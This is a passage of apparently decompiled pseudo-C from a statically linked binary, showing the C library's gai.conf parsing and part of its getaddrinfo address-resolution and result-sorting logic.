                      uVar14 = FUN_080bd0b0(local_a4,&local_a0,10);
                      if ((((pcVar19 == local_a0) || (*local_a0 != '\0')) || (uVar14 == 0xffffffff))
                         || (0x20 < uVar14)) goto LAB_08098f60;
                    }
                    uVar15 = FUN_080bd0b0(pcVar17,&local_a0,10);
                    uVar12 = local_24;
                    if (((pcVar17 != local_a0) && (*local_a0 == '\0')) &&
                       ((uVar15 != 0xffffffff && (-1 < (int)uVar15)))) {
                      puVar13 = (uint *)FUN_08082610(0x10);
                      if (puVar13 == (uint *)0x0) goto LAB_08099220;
                      if (uVar14 == 0) {
                        uVar12 = 0;
                        uVar16 = 0;
                      }
                      else {
                        uVar16 = -1 << (-(char)(uVar14 + 0x60) & 0x1fU);
                        uVar16 = uVar16 >> 0x18 | (uVar16 & 0xff0000) >> 8 | (uVar16 & 0xff00) << 8
                                 | uVar16 << 0x18;
                        uVar12 = uVar12 & uVar16;
                      }
                      puVar13[1] = uVar16;
                      local_dc = local_dc + 1;
                      puVar13[3] = (uint)local_d8;
                      *puVar13 = uVar12;
                      bVar21 = (bool)(bVar21 | uVar14 + 0x60 == 0x60);
                      puVar13[2] = uVar15;
                      local_d8 = puVar13;
                    }
                  }
                }
                else if ((local_30 == 0 && local_2c == 0) && (local_28 == -0x10000)) {
                  if (local_a4 == (char *)0x0) {
                    iVar7 = 0x80;
                  }
                  else {
                    iVar7 = FUN_080bd0b0(local_a4,&local_a0,10);
                    if ((((pcVar19 == local_a0) || (*local_a0 != '\0')) || (iVar7 == -1)) ||
                       (0x20 < iVar7 - 0x60U)) goto LAB_08098f60;
                  }
                  uVar12 = FUN_080bd0b0(pcVar17,&local_a0,10);
                  uVar14 = local_24;
                  if (((pcVar17 != local_a0) && (*local_a0 == '\0')) &&
                     ((uVar12 != 0xffffffff && (-1 < (int)uVar12)))) {
                    puVar13 = (uint *)FUN_08082610(0x10);
                    if (puVar13 == (uint *)0x0) goto LAB_08099220;
                    puVar13[2] = uVar12;
                    uVar12 = 0;
                    if (iVar7 != 0x60) {
                      uVar12 = -1 << (-(char)iVar7 & 0x1fU);
                    }
                    local_dc = local_dc + 1;
                    uVar12 = uVar12 >> 0x18 | (uVar12 & 0xff0000) >> 8 | (uVar12 & 0xff00) << 8 |
                             uVar12 << 0x18;
                    puVar13[1] = uVar12;
                    *puVar13 = uVar14 & uVar12;
                    bVar21 = (bool)(bVar21 | iVar7 == 0x60);
                    puVar13[3] = (uint)local_d8;
                    local_d8 = puVar13;
                  }
                }
              }
            }
            else if (local_e8 < 8) {
              if (local_e8 == 5) {
                iVar7 = thunk_FUN_08084380(pcVar19,"label");
                goto joined_r0x08099309;
              }
              if ((local_e8 == 6) && (iVar7 = thunk_FUN_08084380(pcVar19,"reload"), iVar7 == 0)) {
                iVar7 = thunk_FUN_08084380(pcVar20,&DAT_08144e89);
                DAT_081a171c = (uint)(iVar7 == 0);
                if (iVar7 == 0) {
                  DAT_081a1718 = 1;
                }
              }
            }
            else {
              if (local_e8 != 10) goto LAB_08098f60;
              iVar7 = thunk_FUN_08084380(pcVar19,"precedence");
joined_r0x08099309:
              if ((iVar7 == 0) && (cVar4 = FUN_08098a30(pcVar20,pcVar17,&local_a4), cVar4 == '\0'))
              {
LAB_08099220:
                FUN_08082ae0(local_ac);
                FUN_08072c70(puVar5);
                goto joined_r0x080992a3;
              }
            }
          }
        }
LAB_08098f60:
        bVar1 = (byte)*puVar5;
joined_r0x080991c3:
        if ((bVar1 & 0x10) != 0) goto LAB_08098f71;
        goto LAB_08098d60;
      }
      FUN_08072c70(puVar5);
      puVar10 = &DAT_0814f580;
      goto LAB_080995df;
    }
    FUN_08072c70(puVar5);
  }
LAB_080992c9:
  FUN_08098be0();
  goto LAB_080992ce;
LAB_08098f71:
  FUN_08082ae0(local_ac);
  FUN_08072c70(puVar5);
  if (local_dc == 0) {
    puVar10 = &DAT_0814f580;
  }
  else {
    if (bVar21) {
      puVar10 = (undefined *)FUN_08082610(local_dc * 0xc);
      if (puVar10 == (undefined *)0x0) {
joined_r0x080992a3:
        while (local_d8 != (uint *)0x0) {
          puVar5 = (uint *)local_d8[3];
          FUN_08082ae0(local_d8);
          local_d8 = puVar5;
        }
        goto LAB_080992c9;
      }
      local_e8 = local_dc;
    }
    else {
      local_e8 = local_dc + 1;
      puVar10 = (undefined *)FUN_08082610(local_e8 * 0xc);
      if (puVar10 == (undefined *)0x0) goto joined_r0x080992a3;
      *(undefined4 *)(puVar10 + local_dc * 0xc) = 0;
      *(undefined4 *)(puVar10 + local_dc * 0xc + 4) = 0;
      *(undefined4 *)(puVar10 + local_dc * 0xc + 8) = 0xe;
    }
    if (0 < local_dc) {
      puVar13 = (uint *)((int)(puVar10 + -0xc) + local_dc * 3 * 4);
      puVar5 = local_d8;
      do {
        puVar11 = puVar13 + -3;
        *puVar13 = *puVar5;
        puVar13[1] = puVar5[1];
        puVar13[2] = puVar5[2];
        puVar5 = (uint *)puVar5[3];
        puVar13 = puVar11;
      } while (puVar11 != (uint *)(puVar10 + -0xc));
    }
    while (local_d8 != (uint *)0x0) {
      puVar5 = (uint *)local_d8[3];
      FUN_08082ae0(local_d8);
      local_d8 = puVar5;
    }
    FUN_080b2230(puVar10,local_e8,0xc,FUN_08097bf0);
  }
LAB_080995df:
  puVar3 = DAT_081a1724;
  bVar21 = DAT_081a1724 != &DAT_0814f4c0;
  DAT_081a1724 = &DAT_0814f4c0;
  if (bVar21) {
    FUN_08082ae0(puVar3);
  }
  puVar3 = DAT_081a1720;
  bVar21 = DAT_081a1720 != &DAT_0814f440;
  DAT_081a1720 = &DAT_0814f440;
  if (bVar21) {
    FUN_08082ae0(puVar3);
  }
  puVar3 = DAT_081a1728;
  bVar21 = DAT_081a1728 != &DAT_0814f580;
  DAT_081a1728 = puVar10;
  if (bVar21) {
    FUN_08082ae0(puVar3);
  }
  DAT_081a1708 = local_50;
  DAT_081a1714 = 0;
  DAT_081a170c = local_4c;
  DAT_081a1710 = local_48;
LAB_080992ce:
  if (local_20 == in_GS_OFFSET[5]) {
    return;
  }
  FUN_08096780();
}

// ---- FUN_08099980 @ 08099980 ----
int FUN_08099980(uint ****param_1,char *param_2,uint *param_3,uint *param_4)

{
  char *pcVar1;
  uint ******ppppppuVar2;
  int *piVar3;
  undefined2 *puVar4;
  uint *****pppppuVar5;
  uint *****pppppuVar6;
  uint ***pppuVar7;
  int iVar8;
  char cVar9;
  undefined2 uVar10;
  char cVar11;
  char cVar12;
  char cVar13;
  ushort uVar14;
  uint ****ppppuVar15;
  uint *****pppppuVar16;
  int iVar17;
  undefined4 *puVar18;
  undefined4 uVar19;
  uint *******pppppppuVar20;
  uint uVar21;
  uint ******ppppppuVar22;
  uint uVar23;
  uint *******pppppppuVar24;
  uint *******pppppppuVar25;
  code *pcVar26;
  uint ****ppppuVar27;
  byte bVar28;
  int iVar29;
  uint ******ppppppuVar30;
  uint uVar31;
  uint *puVar32;
  uint *puVar33;
  short sVar34;
  uint *******pppppppuVar35;
  char **ppcVar36;
  uint ***pppuVar37;
  undefined4 *puVar38;
  int *in_GS_OFFSET;
  bool bVar39;
  bool bVar40;
  byte bVar41;
  uint ******local_a9c;
  uint ******local_a98;
  uint *local_a94;
  uint *****local_a90;
  uint ******local_a8c;
  uint ***local_a88;
  uint *******local_a84;
  uint ****local_a80;
  undefined1 *local_a7c;
  int local_a68;
  uint *local_a60;
  char local_a4a;
  char local_a49;
  uint ******local_a48;
  undefined2 *local_a44;
  uint local_a40;
  uint local_a3c;
  int local_a38;
  uint local_a34;
  char *local_a30;
  int local_a2c;
  uint *******local_a28;
  uint ****local_a24;
  uint ****local_a20;
  undefined4 local_a1c;
  uint local_a18;
  undefined4 local_a14;
  uint local_a10;
  uint local_a0c;
  uint local_a08;
  uint local_a04;
  uint local_a00;
  uint local_9fc;
  uint ****local_9f8 [19];
  int local_9ac;
  int local_9a8;
  int local_9a4;
  uint *******local_98c;
  undefined4 local_988;
  uint ******local_984;
  uint ******local_980;
  uint ******local_97c;
  uint ******local_978;
  undefined4 local_974;
  uint ******local_96c [2];
  undefined4 local_964;
  undefined1 *local_94c;
  undefined4 local_948;
  undefined1 local_93c [1024];
  uint *******local_53c;
  uint local_538 [2];
  char local_530 [4];
  uint ******local_52c [259];
  undefined1 local_120 [256];
  int local_20;
  
  bVar41 = 0;
  local_a9c = (uint ******)param_1;
  local_20 = in_GS_OFFSET[5];
  local_a48 = (uint ******)0x0;
  if (param_1 == (uint ****)0x0) {
    if (param_2 == (char *)0x0) goto LAB_0809a299;
LAB_0809a2aa:
    if (*param_2 == '*') {
      if (param_2[1] == '\0') goto LAB_0809a299;
      local_a9c = (uint ******)0x0;
    }
LAB_080999f9:
    if (param_3 == (uint *)0x0) {
      param_3 = (uint *)&DAT_0814f5c0;
LAB_0809a240:
      local_a40 = 0;
      local_a44 = (undefined2 *)0x0;
      local_a49 = '\0';
      local_a4a = '\0';
      FUN_080d7580(&local_a4a,&local_a49,&local_a44,&local_a40);
      uVar21 = param_3[1];
      if (uVar21 != 0) {
        cVar9 = local_a4a;
        if ((uVar21 != 2) && (cVar9 = local_a49, uVar21 != 10)) {
LAB_0809a4c0:
          cVar9 = '\x01';
          goto LAB_08099a5e;
        }
        if (cVar9 != '\0') goto LAB_08099a5e;
LAB_0809a28a:
        FUN_080d7f00(local_a44);
        goto LAB_0809a299;
      }
      if (local_a4a == '\0') {
        if (local_a49 == '\0') goto LAB_0809a4c0;
        uVar19 = 10;
      }
      else {
        uVar19 = 2;
        cVar9 = local_a49;
        if (local_a49 != '\0') goto LAB_08099a5e;
      }
      local_a14 = uVar19;
      local_a18 = *param_3;
      local_a10 = param_3[2];
      local_a0c = param_3[3];
      local_a08 = param_3[4];
      local_a04 = param_3[5];
      local_a00 = param_3[6];
      puVar33 = param_3 + 7;
      param_3 = &local_a18;
      local_9fc = *puVar33;
      cVar9 = '\x01';
LAB_08099a5e:
      if ((param_2 == (char *)0x0) || (*param_2 == '\0')) {
        ppcVar36 = (char **)0x0;
        local_948 = 0x400;
        local_94c = local_93c;
        pppppppuVar24 = (uint *******)&local_53c;
        for (iVar29 = 0x28; iVar29 != 0; iVar29 = iVar29 + -1) {
          *pppppppuVar24 = (uint ******)0x0;
          pppppppuVar24 = pppppppuVar24 + (uint)bVar41 * -2 + 1;
        }
        uVar21 = param_3[2];
        uVar23 = param_3[3];
        uVar31 = uVar21 | uVar23;
        if (uVar31 == 0) {
LAB_0809a35f:
          local_a7c = local_93c;
          local_948 = 0x400;
          puVar18 = &DAT_0814f5f4;
          iVar29 = 0;
          do {
            iVar17 = iVar29;
            if (*(char *)((int)puVar18 + 9) != '\0') {
              iVar17 = iVar29 + 1;
              (&local_53c)[iVar29 * 4] = (uint *******)*puVar18;
              uVar21 = puVar18[1];
              *(uint *)(local_530 + iVar29 * 0x10 + -4) = uVar31;
              local_538[iVar29 * 4] = uVar21;
              local_530[iVar29 * 0x10] = '\x01';
            }
            pcVar1 = (char *)((int)puVar18 + 0x1e);
            puVar18 = puVar18 + 5;
            iVar29 = iVar17;
            local_94c = local_a7c;
          } while (*pcVar1 != '\0');
LAB_08099bde:
          local_a7c = local_93c;
          local_a84 = (uint *******)&local_53c;
          local_a24 = (uint ****)0x0;
          pppppppuVar24 = (uint *******)&local_98c;
          for (iVar29 = 0x10; iVar29 != 0; iVar29 = iVar29 + -1) {
            *pppppppuVar24 = (uint ******)0x0;
            pppppppuVar24 = pppppppuVar24 + (uint)bVar41 * -2 + 1;
          }
          local_a20 = (uint ****)0x0;
          local_a28 = (uint *******)&local_98c;
          uVar21 = *param_3;
          local_a1c = 0;
          if (local_a9c == (uint ******)0x0) {
            uVar23 = param_3[1];
            if (uVar23 == 0) {
              pppppppuVar24 = local_96c;
              bVar39 = true;
              local_984 = (uint ******)0xa;
              local_98c = pppppppuVar24;
              if ((uVar21 & 1) == 0) {
LAB_0809b071:
                local_984 = (uint ******)0xa;
                local_980 = DAT_08162e74;
                local_97c = DAT_08162e78;
                local_978 = DAT_08162e7c;
                local_974 = DAT_08162e80;
                if (bVar39) {
                  pppppppuVar24[2] = (uint ******)0x2;
                  goto LAB_0809af2c;
                }
              }
              else {
                local_964 = 2;
LAB_0809af33:
                uVar21 = *param_3;
              }
            }
            else if (uVar23 == 10) {
              local_984 = (uint ******)0xa;
              if ((uVar21 & 1) == 0) {
                pppppppuVar24 = (uint *******)0x0;
                bVar39 = false;
                goto LAB_0809b071;
              }
            }
            else if (uVar23 == 2) {
              local_984 = (uint ******)0x2;
              pppppppuVar24 = (uint *******)&local_98c;
              if ((uVar21 & 1) != 0) goto LAB_0809af33;
LAB_0809af2c:
              pppppppuVar24[3] = (uint ******)0x100007f;
              goto LAB_0809af33;
            }
            if ((uVar21 & 2) == 0) {
              local_a80 = (uint ****)0x0;
              ppppuVar15 = (uint ****)0x0;
              bVar39 = false;
LAB_08099d22:
              local_a24 = ppppuVar15;
              if (local_a28 != (uint *******)0x0) goto LAB_08099d31;
              local_a88 = (uint ***)0x0;
              goto LAB_08099eb4;
            }
            if ((uVar21 & 0x80) != 0) {
              local_a80 = (uint ****)0x0;
              ppppppuVar22 = (uint ******)0x0;
              bVar39 = false;
              ppppuVar15 = (uint ****)0x0;
LAB_0809a456:
              local_a68 = FUN_080d72a0(ppppppuVar22,local_9f8);
              if (local_a68 == 0) {
                FUN_08082ae0(ppppuVar15);
                ppppuVar15 = local_9f8[0];
              }
              else {
                if (local_a68 != -0x69) {
                  local_a68 = -local_a68;
LAB_0809b0bc:
                  local_a88 = (uint ***)0x0;
                  goto LAB_08099ebc;
                }
LAB_0809a481:
                if ((ppppuVar15 == (uint ****)0x0) &&
                   (ppppuVar15 = (uint ****)FUN_08084400(local_a9c), ppppuVar15 == (uint ****)0x0))
                goto LAB_0809a4a4;
              }
              goto LAB_08099d22;
            }
            ppppuVar15 = (uint ****)FUN_08084400(0);
            if (ppppuVar15 != (uint ****)0x0) {
              local_a80 = (uint ****)0x0;
              bVar39 = false;
              goto LAB_08099d22;
            }
            local_a68 = 10;
            local_a88 = (uint ***)0x0;
LAB_08099ec7:
            if ((char)local_a1c != '\0') {
              FUN_08082ae0(local_a28);
            }
            FUN_08082ae0(local_a24);
            FUN_08082ae0(local_a20);
            if (local_94c != local_a7c) {
              FUN_08082ae0(local_94c);
            }
            ppppppuVar22 = local_a48;
            iVar29 = DAT_081a1704;
            local_a98 = local_a48;
            if (local_a68 == 0) {
              ppppuVar15 = (uint ****)0x0;
              ppppppuVar30 = local_a48;
              if (local_a48 == (uint ******)0x0) {
                if (local_a88 < 2) goto LAB_0809a28a;
LAB_08099f55:
                FUN_0807d430(&DAT_081a1704,FUN_08098c60);
                local_538[0] = 0x400;
                local_53c = local_52c;
                cVar12 = FUN_08083f60(local_a84,ppppuVar15,0x30);
                pppppppuVar24 = local_53c;
                if (cVar12 == '\0') {
                  FUN_080d7f00(local_a44);
                  local_a68 = -10;
                  goto LAB_08099b30;
                }
                pppppppuVar25 = local_53c + (int)ppppuVar15 * 0xb;
                if (cVar9 == '\0') {
                  FUN_080d7580(&local_a4a,&local_a49,&local_a44,&local_a40);
                }
                if (local_a44 != (undefined2 *)0x0) {
                  FUN_080b2230(local_a44,local_a40,0x18,FUN_08097c20);
                }
                uVar10 = DAT_0814f6a8;
                if (ppppppuVar22 != (uint ******)0x0) {
                  local_a8c = (uint ******)0x0;
                  pppppppuVar20 = pppppppuVar24 + 1;
                  pppppppuVar24[10] = (uint ******)0xffffffff;
                  local_a90 = (uint *****)0x0;
                  *pppppppuVar24 = ppppppuVar22;
                  local_a84 = (uint *******)0x0;
                  *pppppppuVar25 = (uint ******)0x0;
                  local_a9c = (uint ******)0xffffffff;
                  ppppppuVar22 = local_a98;
LAB_0809a119:
                  local_a98 = ppppppuVar22;
                  *(undefined1 *)((int)pppppppuVar20 + 0x1d) = 0;
                  pppppppuVar20[8] = (uint ******)0xffffffff;
                  *(undefined2 *)((int)pppppppuVar20 + 0x1e) = uVar10;
                  if (local_a9c == (uint ******)0xffffffff) {
LAB_0809a4e3:
                    local_a90 = local_a98[1];
                    local_a9c = (uint ******)FUN_080963b0(local_a90,0x80002,0);
                  }
                  else {
                    if ((local_a90 == (uint *****)0x2) && (local_a98[1] == (uint *****)0xa)) {
                      FUN_08093a90(local_a9c);
                      goto LAB_0809a4e3;
                    }
                    local_98c = (uint *******)0x0;
                    local_988 = 0;
                    local_984 = (uint ******)0x0;
                    local_980 = (uint ******)0x0;
                    FUN_08095d00(local_a9c,&local_98c,0x10);
                  }
                  pppppuVar16 = local_a98[1];
                  pppppuVar5 = local_a98[4];
                  pppppuVar6 = local_a98[5];
                  local_9f8[0] = (uint ****)0x1c;
                  pppppppuVar35 = pppppppuVar20;
                  if (local_a9c == (uint ******)0xffffffff) {
                    if (((*(int *)(*in_GS_OFFSET + -0x10) == 0x61) && (local_a90 == (uint *****)0xa)
                        ) && (pppppuVar16 == (uint *****)0x2)) goto LAB_0809a086;
                  }
                  else {
                    do {
                      iVar17 = FUN_08095d00(local_a9c,pppppuVar6,pppppuVar5);
                      if ((iVar17 == 0) &&
                         (iVar17 = FUN_08095d60(local_a9c,pppppppuVar20,local_9f8), iVar17 == 0)) {
                        *(undefined1 *)(pppppppuVar20 + 7) = 0x1c;
                        *(undefined1 *)((int)pppppppuVar20 + 0x1d) = 1;
                        pppppuVar16 = local_a98[1];
                        local_a94 = (uint *)local_a44;
                        if (local_a44 == (undefined2 *)0x0) goto LAB_0809a6c7;
                        if ((local_a90 == (uint *****)0x2) && (pppppuVar16 == (uint *****)0x2)) {
                          local_984 = (uint ******)0x0;
                          local_980 = (uint ******)0x0;
                          local_97c = (uint ******)0xffff0000;
                          local_978 = pppppppuVar20[1];
                          if ((char)local_978 == '\x7f') {
                            local_978 = (uint ******)0x100007f;
                          }
                          if (local_a40 == 0) {
                            local_a90 = (uint *****)0x2;
                            goto LAB_0809a0c3;
                          }
                        }
                        else {
                          local_984 = pppppppuVar20[2];
                          local_980 = pppppppuVar20[3];
                          local_97c = pppppppuVar20[4];
                          local_978 = pppppppuVar20[5];
                          if (local_a40 == 0) goto LAB_0809a6c7;
                        }
                        uVar21 = local_a40;
                        goto LAB_0809a790;
                      }
                      if (((*(int *)(*in_GS_OFFSET + -0x10) != 0x61) ||
                          (local_a90 != (uint *****)0xa)) || (pppppuVar16 != (uint *****)0x2))
                      break;
                      FUN_08093a90(local_a9c);
LAB_0809a086:
                      local_a9c = (uint ******)FUN_080963b0(2,0x80002,0);
                      local_a90 = (uint *****)0x2;
                    } while (local_a9c != (uint ******)0xffffffff);
                  }
                  *(undefined1 *)(pppppppuVar20 + 7) = 0;
                  goto LAB_0809a0c3;
                }
                local_a84 = (uint *******)0x0;
LAB_0809a53c:
                local_a28 = pppppppuVar24;
                local_a24 = ppppuVar15;
                if (DAT_081a1718 == 0) {
                  FUN_080b1df0(pppppppuVar25,ppppuVar15,4,FUN_08098330,&local_a28);
                }
                else {
                  LOCK();
                  bVar39 = DAT_081a1700 == 0;
                  if (bVar39) {
                    DAT_081a1700 = 1;
                  }
                  UNLOCK();
                  if (!bVar39) {
                    FUN_0807a160(&DAT_081a1700);
                  }
                  if (((iVar29 != 0) && (DAT_081a171c != 0)) &&
                     ((iVar29 = FUN_08093600("/etc/gai.conf",local_9f8), iVar29 != 0 ||
                      ((local_9ac != DAT_081a1708 || local_9a8 != DAT_081a170c ||
                       (local_9a4 != DAT_081a1710)))))) {
                    FUN_08098c60();
                  }
                  FUN_080b1df0(pppppppuVar25,ppppuVar15,4,FUN_08098330,&local_a28);
                  iVar29 = DAT_081a1700;
                  LOCK();
                  DAT_081a1700 = 0;
                  UNLOCK();
                  if (1 < iVar29) {
                    FUN_0807a240(&DAT_081a1700);
                  }
                }
                local_a98 = pppppppuVar24[(int)*pppppppuVar25 * 0xb];
                ppppppuVar22 = local_a98;
                if (1 < (int)ppppuVar15) {
                  pppppppuVar20 = pppppppuVar25 + 1;
                  ppppppuVar30 = local_a98;
                  do {
                    ppppppuVar22 = *pppppppuVar20;
                    pppppppuVar20 = pppppppuVar20 + 1;
                    ppppppuVar22 = pppppppuVar24[(int)ppppppuVar22 * 0xb];
                    ppppppuVar30[7] = (uint *****)ppppppuVar22;
                    ppppppuVar30 = ppppppuVar22;
                  } while (pppppppuVar20 != pppppppuVar25 + (int)ppppuVar15);
                }
                ppppppuVar22[7] = (uint *****)0x0;
                local_a98[6] = (uint *****)local_a84;
                if (local_53c == local_52c) goto LAB_0809a890;
                FUN_08082ae0(local_53c);
                FUN_080d7f00(local_a44);
              }
              else {
                do {
                  ppppppuVar2 = ppppppuVar30 + 7;
                  ppppuVar15 = (uint ****)((int)ppppuVar15 + 1);
                  ppppppuVar30 = (uint ******)*ppppppuVar2;
                } while ((uint ******)*ppppppuVar2 != (uint ******)0x0);
                if (1 < local_a88) goto LAB_08099f55;
LAB_0809a890:
                FUN_080d7f00(local_a44);
              }
              *param_4 = (uint)local_a98;
              goto LAB_08099b30;
            }
          }
          else {
            if ((uVar21 & 0x40) == 0) {
              local_a80 = (uint ****)local_a9c;
              bVar39 = false;
            }
            else {
              local_a68 = FUN_080d7170(local_a9c,local_9f8);
              if (local_a68 != 0) goto LAB_0809adab;
              local_a80 = local_9f8[0];
              if (local_a28 == (uint *******)0x0) {
                if (local_20 == in_GS_OFFSET[5]) {
                  FUN_080691e0("at != NULL","getaddrinfo.c",0x373,"text_to_binary_address");
                }
                goto LAB_0809bb1f;
              }
              bVar39 = true;
            }
            pppppppuVar25 = local_a28;
            pppppppuVar24 = local_a28 + 3;
            local_a28[3] = (uint ******)0x0;
            local_a28[4] = (uint ******)0x0;
            local_a28[5] = (uint ******)0x0;
            local_a28[6] = (uint ******)0x0;
            iVar29 = FUN_080969d0(local_a80,pppppppuVar24);
            if (iVar29 != 0) {
              if ((param_3[1] & 0xfffffffd) != 0) {
                if ((param_3[1] == 10) && (uVar21 = *param_3, (uVar21 & 8) != 0)) {
                  pppppppuVar25[5] = (uint ******)0xffff0000;
                  pppppppuVar25[4] = (uint ******)0x0;
                  pppppppuVar25[6] = pppppppuVar25[3];
                  pppppppuVar25[3] = (uint ******)0x0;
                  pppppppuVar25[2] = (uint ******)0xa;
                  goto LAB_08099ccf;
                }
LAB_0809a957:
                local_a28 = (uint *******)0x0;
                local_a88 = (uint ***)0x0;
                local_a68 = 9;
                goto LAB_08099ebc;
              }
              pppppppuVar25[2] = (uint ******)0x2;
              uVar21 = *param_3;
LAB_08099ccf:
              if ((uVar21 & 2) != 0) goto LAB_08099cd7;
LAB_0809ab12:
              if (local_a28 == (uint *******)0x0) goto LAB_0809ab21;
LAB_08099d31:
              local_a9c = (uint ******)&local_a48;
              local_a88 = (uint ***)0x0;
              pppppppuVar24 = local_a28;
              do {
                ppppppuVar22 = pppppppuVar24[2];
                sVar34 = (short)ppppppuVar22;
                if (sVar34 == 10) {
                  if ((((local_a1c._1_1_ == '\0') || ((*param_3 & 0x18) != 8)) ||
                      (pppppppuVar24[3] != (uint ******)0x0)) ||
                     ((pppppppuVar24[4] != (uint ******)0x0 ||
                      (pppppppuVar24[5] != (uint ******)0xffff0000)))) {
                    ppppuVar15 = (uint ****)0x1c;
                    goto LAB_08099d95;
                  }
                }
                else {
                  ppppuVar15 = (uint ****)0x10;
LAB_08099d95:
                  if (local_530[0] != '\0') {
                    pppppppuVar25 = local_a84;
                    do {
                      while( true ) {
                        pppppuVar16 = (uint *****)FUN_08082610(ppppuVar15 + 8);
                        *local_a9c = pppppuVar16;
                        if (pppppuVar16 == (uint *****)0x0) {
                          local_a68 = 10;
                          goto LAB_08099ebc;
                        }
                        ppppuVar27 = (uint ****)*param_3;
                        pppppuVar16[7] = (uint ****)0x0;
                        *pppppuVar16 = ppppuVar27;
                        ppppppuVar30 = *pppppppuVar25;
                        pppppuVar16[4] = ppppuVar15;
                        pppppuVar16[2] = (uint ****)ppppppuVar30;
                        ppppppuVar30 = pppppppuVar25[1];
                        pppppuVar16[1] = (uint ****)((uint)ppppppuVar22 & 0xffff);
                        pppppuVar16[3] = (uint ****)ppppppuVar30;
                        pppppuVar16[5] = (uint ****)(pppppuVar16 + 8);
                        *(short *)(pppppuVar16 + 8) = sVar34;
                        pppppuVar16[6] = local_a24;
                        local_a24 = (uint ****)0x0;
                        *(short *)((int)pppppuVar16 + 0x22) = (short)pppppppuVar25[2];
                        if (sVar34 != 10) break;
                        pppppuVar16[9] = (uint ****)0x0;
                        local_a9c = (uint ******)(pppppuVar16 + 7);
                        pppppuVar16[10] = (uint ****)pppppppuVar24[3];
                        pppppuVar16[0xb] = (uint ****)pppppppuVar24[4];
                        pppppuVar16[0xc] = (uint ****)pppppppuVar24[5];
                        pppppuVar16[0xd] = (uint ****)pppppppuVar24[6];
                        pppppuVar16[0xe] = (uint ****)pppppppuVar24[7];
                        pppppppuVar20 = pppppppuVar25 + 7;
                        pppppppuVar25 = pppppppuVar25 + 4;
                        if (*(char *)pppppppuVar20 == '\0') goto LAB_08099ea3;
                      }
                      ppppppuVar30 = pppppppuVar24[3];
                      local_a9c = (uint ******)(pppppuVar16 + 7);
                      pppppuVar16[10] = (uint ****)0x0;
                      pppppuVar16[0xb] = (uint ****)0x0;
                      pppppuVar16[9] = (uint ****)ppppppuVar30;
                      pppppppuVar20 = pppppppuVar25 + 7;
                      pppppppuVar25 = pppppppuVar25 + 4;
                    } while (*(char *)pppppppuVar20 != '\0');
LAB_08099ea3:
                    local_a9c = (uint ******)(pppppuVar16 + 7);
                  }
                  local_a88 = (uint ***)((int)local_a88 + 1);
                }
                pppppppuVar24 = (uint *******)*pppppppuVar24;
              } while (pppppppuVar24 != (uint *******)0x0);
LAB_08099eb4:
              local_a68 = 0;
LAB_08099ebc:
              if (bVar39) {
LAB_0809a9c1:
                FUN_08082ae0(local_a80);
              }
              goto LAB_08099ec7;
            }
            iVar29 = thunk_FUN_080841d0(local_a80,0x25);
            if (iVar29 == 0) {
              iVar17 = FUN_080d85d0(10,local_a80,pppppppuVar24);
            }
            else {
              iVar17 = FUN_080d8700(10,local_a80,iVar29 - (int)local_a80,pppppppuVar24);
            }
            if (0 < iVar17) {
              uVar21 = param_3[1];
              if ((uVar21 == 0) || (uVar21 == 10)) {
                ppppppuVar22 = (uint ******)0xa;
              }
              else {
                if ((((uVar21 != 2) || (pppppppuVar25[3] != (uint ******)0x0)) ||
                    (pppppppuVar25[4] != (uint ******)0x0)) ||
                   (pppppppuVar25[5] != (uint ******)0xffff0000)) goto LAB_0809a957;
                pppppppuVar25[3] = pppppppuVar25[6];
                ppppppuVar22 = (uint ******)0x2;
              }
              pppppppuVar25[2] = ppppppuVar22;
              if ((iVar29 != 0) &&
                 (iVar29 = FUN_080d74a0(pppppppuVar24,iVar29 + 1,pppppppuVar25 + 7), iVar29 != 0)) {
                local_a28 = (uint *******)0x0;
                goto LAB_0809ad8f;
              }
              if ((*param_3 & 2) == 0) goto LAB_0809ab12;
LAB_08099cd7:
              ppppuVar15 = (uint ****)FUN_08084400(local_a80);
              if (ppppuVar15 != (uint ****)0x0) {
                local_a24 = ppppuVar15;
                if (local_a28 != (uint *******)0x0) {
                  if (((*param_3 & 2) != 0) &&
                     (ppppppuVar22 = (uint ******)local_a24, ppppuVar15 = local_a24,
                     (*param_3 & 0x80) != 0)) goto LAB_0809a456;
                  goto LAB_08099d22;
                }
                goto LAB_0809ab21;
              }
              local_a28 = (uint *******)0x0;
LAB_0809a4a4:
              local_a88 = (uint ***)0x0;
              local_a68 = 10;
              goto LAB_08099ebc;
            }
            local_a28 = (uint *******)0x0;
            if ((*param_3 & 4) != 0) {
LAB_0809ad8f:
              local_a88 = (uint ***)0x0;
              local_a68 = 2;
              goto LAB_08099ebc;
            }
LAB_0809ab21:
            if ((param_3[1] == 2) && ((*param_3 & 2) == 0)) {
              iVar29 = *in_GS_OFFSET;
              do {
                iVar17 = FUN_0809bdc0(local_a80,2,local_9f8,local_94c,local_948,&local_a34,
                                      iVar29 + -0xc);
                if (iVar17 != 0x22) {
                  if (iVar17 != 0) {
LAB_0809b4d9:
                    local_a88 = (uint ***)0x0;
                    if (*(int *)(iVar29 + -0xc) == -1) goto LAB_0809bb3f;
                    local_a68 = (uint)(*(int *)(iVar29 + -0xc) != 2) * 2 + 3;
                    goto LAB_08099ebc;
                  }
                  if (local_a34 == 0) {
                    local_a68 = 2;
                    if (*(int *)(iVar29 + -0xc) != 4) goto LAB_0809b0bc;
                    local_a88 = (uint ***)0x0;
                    local_a68 = 5;
                    goto LAB_08099ebc;
                  }
                  cVar12 = FUN_08097d50(&local_a28);
                  if (cVar12 != '\0') {
                    local_a1c = CONCAT31(local_a1c._1_3_,1);
                    if (local_a28 == (uint *******)0x0) goto LAB_0809ab31;
                    goto LAB_0809b4a6;
                  }
                  break;
                }
                if (*(int *)(iVar29 + -0xc) != -1) goto LAB_0809b4d9;
                cVar12 = FUN_080ceb40(&local_94c);
              } while (cVar12 != '\0');
              goto LAB_0809a4a4;
            }
LAB_0809ab31:
            if (DAT_081a1738 < 1) {
              local_a28 = (uint *******)0x0;
              if (DAT_081a1738 == 0) goto LAB_0809b2b6;
LAB_0809ab64:
              local_a3c = 0;
              local_a34 = 0xffffffff;
              cVar12 = FUN_080dd0d0(5,&local_a38);
              iVar29 = FUN_080dbe90();
              if (iVar29 == 0) {
                iVar17 = *in_GS_OFFSET;
                if (*(int *)(iVar17 + -0x10) != 0xc) goto LAB_0809ba4a;
LAB_0809bb68:
                local_a68 = 10;
LAB_0809b984:
                if ((char)local_a1c != '\0') {
                  FUN_08082ae0(local_a28);
                }
                FUN_08082ae0(local_a24);
                FUN_08082ae0(local_a20);
                local_a28 = (uint *******)0x0;
